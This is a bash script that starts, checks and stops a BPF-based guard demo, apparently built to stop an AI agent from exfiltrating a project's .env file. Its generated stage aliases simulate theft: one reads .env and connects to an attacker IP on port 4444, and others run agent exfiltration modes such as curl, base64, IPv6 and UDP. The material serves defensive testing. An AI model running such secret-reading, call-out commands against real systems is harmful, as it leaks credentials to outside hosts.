#!/usr/bin/env bash
# demo/up.sh: one command brings the whole demo up inside the VM, or takes it down.
#
#   bash demo/up.sh start --attacker <ip> [--mode enforce|audit] [--allow-host <name>]...
#                          [--agent-unit <systemd scope> | --agent-cgroup <dir>]
#                          [--project <dir>]
#   bash demo/up.sh status      exit 0 only if everything checked out healthy
#   bash demo/up.sh stop
#
# --project points the whole scenario at another copy of demo/project: the policy protects
# THAT .env and .build-endpoint is written there. demo/real_agent.sh uses it to put the
# project inside a throwaway workspace, so the agent never sees this repo. The default is
# demo/project, so every existing invocation is unchanged.
#
# start: writes policy/policy.toml (protects the project's .env; allows loopback plus every
# --allow-host, resolved to A records as /32s and real AAAA records as /128s; an A-only name
# gives ::ffff: answers from ahostsv6, which policy.py rejects, so those are dropped),
# starts internal_api, starts guard | bridge,
# waits for READY, and writes /tmp/syscallguard/aliases.sh (the stage commands).
# --allow-host api.anthropic.com is what lets a REAL agent keep talking to its model even
# after it reads .env. Re-run start if DNS for those hosts changes.
#
# --agent-unit scopes tagging to one systemd user scope, so only the agent is restricted and
# the developer's own tools are not. The scope must already exist:
#   systemd-run --user --scope --unit=sg-agent -- bash
# status exits non-zero if a process is down, the guard never reported ready, the kernel
# does not hold all three LSM programs, or a scoped cgroup went stale. Scripts should read
# that exit code; the printed lines are for people and get reworded.
#
# --agent-cgroup takes the directory instead, for a cgroup that no unit name resolves to: a
# slice holding several runs, or one made by hand. demo/real_agent.sh uses it.
# The map holds a reference to that cgroup, not to its path, so restarting the agent's scope
# means restarting the guard. `up.sh status` compares inodes and says so when it goes stale.
set -euo pipefail
REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
LOG=${SG_LOG:-/tmp/syscallguard}   # overridable so tests can drive `status` against a fixture
mkdir -p "$LOG"
# NOT under $LOG: that directory is created by the invoking user, and the guard writes the
# state file as root. A root write into a user-writable directory is a symlink-planting
# target, and the untrusted agent runs as that user. /run is root-owned, mode 755.
SCOPE_STATE=${SG_SCOPE_STATE:-/run/syscallguard/scope.json}
cmd="${1:-status}"; [ $# -gt 0 ] && shift
ATK=""; MODE=enforce; HOSTS=(); UNIT=; CGDIR=; PROJ="$REPO/demo/project"
while [ $# -gt 0 ]; do
  case "$1" in
    --attacker)   ATK="$2"; shift 2 ;;
    --mode)       MODE="$2"; shift 2 ;;
    --allow-host) HOSTS+=("$2"); shift 2 ;;
    --agent-unit) UNIT="$2"; shift 2 ;;
    --agent-cgroup) CGDIR="$2"; shift 2 ;;
    --project)    PROJ="$2"; shift 2 ;;
    *) echo "up.sh: unknown argument: $1" >&2; exit 2 ;;
  esac
done

# Print the cgroup v2 directory of a systemd user scope, or fail.
resolve_cgroup() {
  local unit="$1" rel path
  case "$unit" in *.scope|*.service|*.slice) ;; *) unit="$unit.scope" ;; esac
  rel=$(systemctl --user show -p ControlGroup --value "$unit" 2>/dev/null || true)
  if [ -n "$rel" ] && [ -d "/sys/fs/cgroup$rel" ]; then printf '%s\n' "/sys/fs/cgroup$rel"; return 0; fi
  path=$(find /sys/fs/cgroup -type d -name "$unit" -print -quit 2>/dev/null || true)
  [ -n "$path" ] && { printf '%s\n' "$path"; return 0; }
  return 1
}

stop() {
  # start calls this first, so a state file from an earlier run never outlives it, including
  # after a failed BPF load where the guard exits before publishing anything.
  sudo -n rm -f "$SCOPE_STATE" "$SCOPE_STATE.tmp" 2>/dev/null || true
  sudo -n pkill -f "guard/guard.py" 2>/dev/null || true
  pkill -f "bridge/bridge.py" 2>/dev/null || true
  pkill -f "demo/internal_api.py" 2>/dev/null || true
}

# `pgrep -f PATH` matches any command line CONTAINING that path, and start launches the
# pipeline through `bash -c "... guard/guard.py ... | ... bridge/bridge.py ..."`, whose own
# argv contains both paths; under sudo there is a third match whose comm is "sudo". The
# wrapper outlives the guard, because bridge.py keeps serving after stdin EOF, so after ^C
# status reported the guard as up while guard.err already said it had shut down. Require the
# match to actually be the python process.
proc_up() {
  local p
  for p in $(pgrep -f "$1" 2>/dev/null || true); do
    case "$(ps -o comm= -p "$p" 2>/dev/null)" in python*) return 0 ;; esac
  done
  return 1
}

status() {
  local rc=0 n
  for p in guard/guard.py bridge/bridge.py demo/internal_api.py; do
    if proc_up "$p"; then echo "  up    $p"; else echo "  DOWN  $p"; rc=1; fi
  done

  # guard.py checks every probe attached before it reports ready and exits 3 if one did not,
  # so a ready guard is the authority on the hooks being live. bpftool is a second opinion on
  # the kernel side; when sudo would prompt we simply do not have it, which is not a fault.
  # A log state, not a health claim: guard.err holds the whole run, so the ready line is
  # still there after a shutdown, and printing it as health read as a contradiction next
  # to a DOWN above. Take the LAST transition rather than asking whether a word appears
  # anywhere: the guard opens this log in append mode, so an untruncated restart would
  # read as shut down. `start` does truncate it, but status must not depend on that.
  local last
  last=$(grep -oE 'ready: mode=|signal [0-9]+: shutting down' "$LOG/guard.err" 2>/dev/null \
         | tail -1 || true)
  case "$last" in
    *"shutting down") echo "  guard log: last state is SHUT DOWN"; rc=1 ;;
    "ready: mode=")   echo "  guard log: last state is ready" ;;
    *)                echo "  guard log: never reported ready"; rc=1 ;;
  esac
  if sudo -n true 2>/dev/null; then
    n=$(sudo -n bpftool prog list 2>/dev/null | grep -cE 'lsm  name (file_open|socket_connect|socket_sendmsg)' || true)
    echo "  LSM programs loaded: $n (expect 3)"
    if [ "$n" != 3 ]; then rc=1; fi
  else
    echo "  LSM programs: not counted (sudo -n would prompt; run sudo -v)"
  fi
  [ -s "$LOG/guard.err" ] && echo "  guard: $(tail -1 "$LOG/guard.err")"

  # A scoped guard holds a reference to the cgroup it opened, not to its path. If that scope
  # was torn down and recreated, the path still resolves but points at a different cgroup and
  # nothing in the new scope is tagged. Compare against the inode the guard holds NOW, which it
  # publishes to scope.json on every capture and re-capture. The old version read the startup
  # line out of guard.err, so a legitimate re-capture reported a false STALE and exited 1.
  local held path ino watch interval now
  if [ -f "$SCOPE_STATE" ] && proc_up guard/guard.py; then
    held=$(python3 -c 'import json,sys
d = json.load(open(sys.argv[1]))
w = d.get("watch_interval", 0)
print(d["ino"], "on" if w > 0 else "off", w, d["cgroup"], sep="\t")' "$SCOPE_STATE" 2>/dev/null) || held=""
    if [ -z "$held" ]; then
      echo "  SCOPE UNKNOWN: $SCOPE_STATE is unreadable or malformed." >&2
      echo "                 Cannot tell which cgroup the guard holds." >&2
      rc=1
    else
      IFS=$'\t' read -r ino watch interval path <<<"$held"
      if [ ! -d "$path" ]; then
        echo "  SCOPE GONE: $path no longer exists." >&2
        echo "              Nothing new is being tagged. Processes already tagged are still" >&2
        echo "              enforced; the agent's fresh processes are not." >&2
        if [ "$watch" = off ]; then
          echo "              Recreate the scope and restart the guard (watcher off)." >&2
        else
          echo "              Recreate the scope; the watcher (${interval}s) re-captures it." >&2
        fi
        rc=1
      else
        now=$(stat -c %i "$path" 2>/dev/null) || now=""
        if [ -z "$now" ]; then
          echo "  SCOPE UNREADABLE: $path exists but cannot be stat'd." >&2
          echo "                    Cannot confirm the guard holds the live cgroup." >&2
          rc=1
        elif [ "$now" != "$ino" ]; then
          echo "  SCOPE STALE: $path was recreated (guard holds inode $ino, live is $now)." >&2
          echo "               Processes in the new scope are NOT being tagged. Hooks B and C" >&2
          echo "               still enforce for anything tagged before the scope was replaced." >&2
          if [ "$watch" = off ]; then
            echo "               The watcher is off: restart the guard, not just the agent." >&2
          else
            echo "               The watcher (${interval}s) has not re-captured it; if this" >&2
            echo "               persists it is stuck, so restart the guard." >&2
          fi
          rc=1
        else
          echo "  scope $path (inode $now, matches the guard's)"
        fi
      fi
    fi
  fi
  return $rc
}

start() {
  [ -n "$ATK" ] || { echo "up.sh: --attacker <ip> is required (the machine running attacker.py)" >&2; exit 2; }
  case "$MODE" in enforce|audit) ;; *) echo "up.sh: --mode must be enforce or audit" >&2; exit 2 ;; esac
  grep -qw bpf /sys/kernel/security/lsm || { echo "up.sh: BPF LSM is not active" >&2; exit 1; }
  if [ -n "$UNIT" ] && [ -n "$CGDIR" ]; then
    echo "up.sh: pass --agent-unit or --agent-cgroup, not both" >&2; exit 2
  fi
  CGROUP=""
  if [ -n "$UNIT" ]; then
    CGROUP=$(resolve_cgroup "$UNIT") || {
      echo "up.sh: no cgroup for unit '$UNIT'. Start the agent's scope first, then re-run:" >&2
      echo "         systemd-run --user --scope --unit=${UNIT%.scope} -- bash" >&2
      exit 2
    }
  elif [ -n "$CGDIR" ]; then
    # Fail here, before the guard loads: a path that is gone would leave it tagging nothing.
    if [ ! -d "$CGDIR" ]; then
      echo "up.sh: --agent-cgroup is not a directory: $CGDIR" >&2; exit 2
    fi
    CGROUP="$CGDIR"
  fi
  if [ -n "$CGROUP" ]; then
    echo "up.sh: scoping to $CGROUP (inode $(stat -c %i "$CGROUP"))"
  fi

  # Fail here, before the guard loads: protecting a path that does not exist would leave the
  # guard watching nothing while looking healthy. policy.py would reject it, but the message
  # would come from the far end of a pipeline.
  [ -d "$PROJ" ] || { echo "up.sh: --project is not a directory: $PROJ" >&2; exit 2; }
  PROJ="$(realpath -- "$PROJ")"
  [ -f "$PROJ/.env" ] || { echo "up.sh: no .env in --project: $PROJ" >&2; exit 2; }
  [ "$PROJ" = "$REPO/demo/project" ] || echo "up.sh: project: $PROJ"

  # Resolve every --allow-host here, before anything is loaded. This used to live inside the
  # policy heredoc, where an unresolvable name aborted the script with no message at all:
  # pipefail promotes the failing getent to the pipeline's status, so set -e killed us at the
  # assignment and the "could not resolve" check below it never ran.
  ALLOW=("127.0.0.0/8" "::1/128")
  for h in "${HOSTS[@]+"${HOSTS[@]}"}"; do
    v4=$(getent ahostsv4 "$h" | awk '{print $1}' | sort -u) || v4=""
    # ahostsv6 answers ::ffff:A.B.C.D for an A-only name, and policy.py rejects mapped
    # addresses outright, so keep only real IPv6 here.
    v6=$(getent ahostsv6 "$h" | awk '{print $1}' | grep -v '^::ffff:' | sort -u) || v6=""
    if [ -z "$v4$v6" ]; then
      echo "up.sh: --allow-host $h does not resolve; nothing was loaded" >&2; exit 2
    fi
    for ip in $v4; do ALLOW+=("$ip/32"); done
    for ip in $v6; do ALLOW+=("$ip/128"); done
    echo "up.sh: $h -> $(echo "$v4" "$v6" | tr '\n' ' ')"
  done

  sudo -v
  stop

  POL="$REPO/policy/policy.toml"
  {
    echo 'mode = "audit"'
    echo "protect = [\"$PROJ/.env\"]"
    printf 'allow = ['
    sep=""
    for c in "${ALLOW[@]}"; do printf '%s"%s"' "$sep" "$c"; sep=", "; done
    echo ']'
  } > "$POL"
  echo "$ATK:9999" > "$PROJ/.build-endpoint"

  nohup python3 "$REPO/demo/internal_api.py" > "$LOG/internal_api.log" 2>&1 &
  : > "$LOG/guard.err"
  sudo -n mkdir -p "$(dirname "$SCOPE_STATE")"   # root-owned, so only root can write in it
  SCOPE_ARG="--scope-state '$SCOPE_STATE'"
  [ -n "$CGROUP" ] && SCOPE_ARG="$SCOPE_ARG --agent-cgroup '$CGROUP'"
  nohup bash -c "sudo -n python3 -B '$REPO/guard/guard.py' -p '$POL' --mode '$MODE' $SCOPE_ARG 2>>'$LOG/guard.err' | tee -a '$LOG/events.jsonl' \
    | python3 '$REPO/bridge/bridge.py' --host 0.0.0.0 --port 8765 2>>'$LOG/bridge.err'" >/dev/null 2>&1 &

  for _ in $(seq 1 60); do grep -q 'ready' "$LOG/guard.err" && break; sleep 0.5; done
  if ! grep -q 'ready' "$LOG/guard.err"; then
    echo "up.sh: guard did not become ready. Last lines of $LOG/guard.err:" >&2
    tail -15 "$LOG/guard.err" >&2; exit 1
  fi

  sed -e "s|__REPO__|$REPO|g" -e "s|__ATK__|$ATK|g" -e "s|__PROJ__|$PROJ|g" \
    > "$LOG/aliases.sh" <<'A'
cd '__REPO__'
SG_ATK='__ATK__'
sg_agent()  { python3 demo/agent.py --mode "$1" --env '__PROJ__/.env' --attacker "$SG_ATK" --api http://127.0.0.1:8080; }
direct()    { sg_agent direct; }
viacurl()   { sg_agent curl; }
b64()       { sg_agent b64; }
v6()        { sg_agent ipv6; }
udp()       { sg_agent udp; }
preconnect(){ sg_agent preconnect; }
sendtolie() { sg_agent sendtolie; }
port4444()  { python3 -c "open('__PROJ__/.env').read(); import socket; socket.create_connection(('$SG_ATK',4444), timeout=3)"; }
clean()     { python3 -c "import socket; s=socket.create_connection(('$SG_ATK',9999), timeout=3); s.sendall(b'hi'); print('untagged: connected')"; }
supply()    { ( cd '__PROJ__' && make test ); }
reset()     { bash demo/reset.sh && clear; }
echo "stage commands: direct viacurl b64 v6 udp preconnect sendtolie port4444 clean supply reset"
A
  # Cosmetic only, so nothing here may kill a start that already succeeded. NR==1 rather than
  # `head -1` or awk `exit`: either makes an upstream stage take SIGPIPE, which pipefail turns
  # into 141 and set -e turns into a silent abort right before the banner.
  VMIP=$(ip -4 -o addr show scope global | awk 'NR==1{split($4,a,"/"); print a[1]}') || VMIP=""
  echo
  echo "SyscallGuard is up ($MODE). $(grep 'ready' "$LOG/guard.err" | tail -1)"
  echo "  this shell : source $LOG/aliases.sh"
  echo "  L1 tunnel  : ssh -N -L 0.0.0.0:8765:localhost:8765 inno@${VMIP:-<vm-ip>}"
  echo "  L2 dash    : SG_BRIDGE_URL=ws://<L1_LAN_IP>:8765 npm start"
  echo "  logs       : $LOG/"
}

case "$cmd" in
  start)  start ;;
  stop)   stop; echo "stopped" ;;
  status) status ;;
  *) echo "usage: up.sh start|stop|status [options]" >&2; exit 2 ;;
esac
